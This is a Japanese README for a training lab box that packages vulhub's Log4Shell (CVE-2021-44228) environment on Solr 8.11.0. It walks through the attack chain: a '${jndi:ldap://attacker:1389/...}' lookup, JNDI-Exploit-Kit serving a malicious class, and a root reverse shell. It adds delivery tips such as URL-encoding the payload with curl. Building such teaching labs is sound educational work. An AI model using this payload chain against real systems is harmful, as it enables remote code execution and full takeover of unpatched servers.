# box2-log4shell — Log4Shell (CVE-2021-44228)

vulhub の `log4j/CVE-2021-44228`（Apache Solr 8.11.0 / Log4j 2.14.1）を **vendoring** して使う。
Solr はただの題材で、本体の脆弱性は Log4j 側。入力が `${jndi:...}` を解釈してしまい、一撃で RCE になる。

- 出典: https://github.com/vulhub/vulhub/tree/master/log4j/CVE-2021-44228
- ライセンス: MIT License — Copyright (c) 2017-present phith0n, https://vulhub.org
- 上流構成の証跡: `docker-compose.yml`（この箱の原文コピー。**直接は使わない**）
- 実際の配線: リポジトリ直下 `compose.yaml` の `box2-log4shell` サービス

## 攻撃チェーン
1. Solr 管理 API `/solr/admin/cores?action=...` にペイロードを入れると、`action` の値が Log4j でログ出力される。
2. `${jndi:ldap://attacker:1389/...}` が解釈され、対象 JVM が攻撃箱の LDAP(1389)へ問い合わせ。
3. 攻撃箱の JNDI サーバ(JNDI-Exploit-Kit)が悪性 Reference を返す → 対象が攻撃箱 HTTP(8180)から
   クラスを取得・実行（**対象 JDK 1.8.0_102 < 8u191 でリモート codebase 読込が許可**）→ リバースシェル。
4. **このイメージの Solr は root 実行**なので、一撃 RCE で**そのまま root**（権限昇格は不要）。
   box1 が「段階的に root へ」なのに対し、box2 は「有名 CVE 一撃で即 root」という対比。

> 送信時の注意: ペイロードは **URL エンコード必須**（`{` `}` は素のクエリだと Jetty に落とされ発火しない。
> `curl -G --data-urlencode` を使う）。詳細は手順書。

手順の具体は `docs/handson/02-box2-log4shell.md`、攻撃箱側の道具立ては
`attacker/exploits/box2/`（`fetch-jndi-kit.sh` / `README.md`）。

## 構成・公開ポート
- イメージ: プレビルドの `vulhub/solr:8.11.0` を参照（初回 `make up` で Docker Hub から取得）。
- 公開: **8983 のみ**（ホスト `http://localhost:8983` で Solr 管理 UI）。
  上流が公開する **5005(JVM リモートデバッグ/JDWP) は公開しない**（ハンズオン不要＝最小ポート方針）。
- ネットワーク: `labnet`。攻撃箱からは `box2-log4shell.local:8983`（短い `box2-log4shell` も可）。
- アーキ: `vulhub/solr` は **amd64 のみ**配布 → Apple Silicon 等 arm64 では**エミュレーション実行**
  （compose で `platform: linux/amd64` を明示。起動はやや遅いことがあるが動作する）。

## 意図的な脆弱性（教材ポイント）
- 信頼できない入力を**ロギングライブラリに素通し** → `${jndi:...}` 解釈で外部クラス読込・実行。
- 題材アプリ(Solr)自体ではなく**依存ライブラリ(Log4j)**が穴という構図。

## 通し確認（2026-11-13 実機・Apple Silicon）
- [x] `make up` → `docs/handson/02` の 0〜4 を通しで RCE 成立を確認（攻撃箱 Kali の JRE で
      JNDI-Exploit-Kit が起動、`ExecTemplateJDK8` 取得 → `nc` に **root シェル**）。
- 確認できた要点: ①ペイロードは **URL エンコード必須**（素だと `{}` が落ちて未発火）、
  ②リンクは **JDK 1.8 / trustURLCodebase true** のものを使う、③kit の ref は起動毎に変わる、
  ④安定化は `script`（python3 なし）。JRE フォールバック(公式 Docker)は未使用（Kali の JRE で動作）。
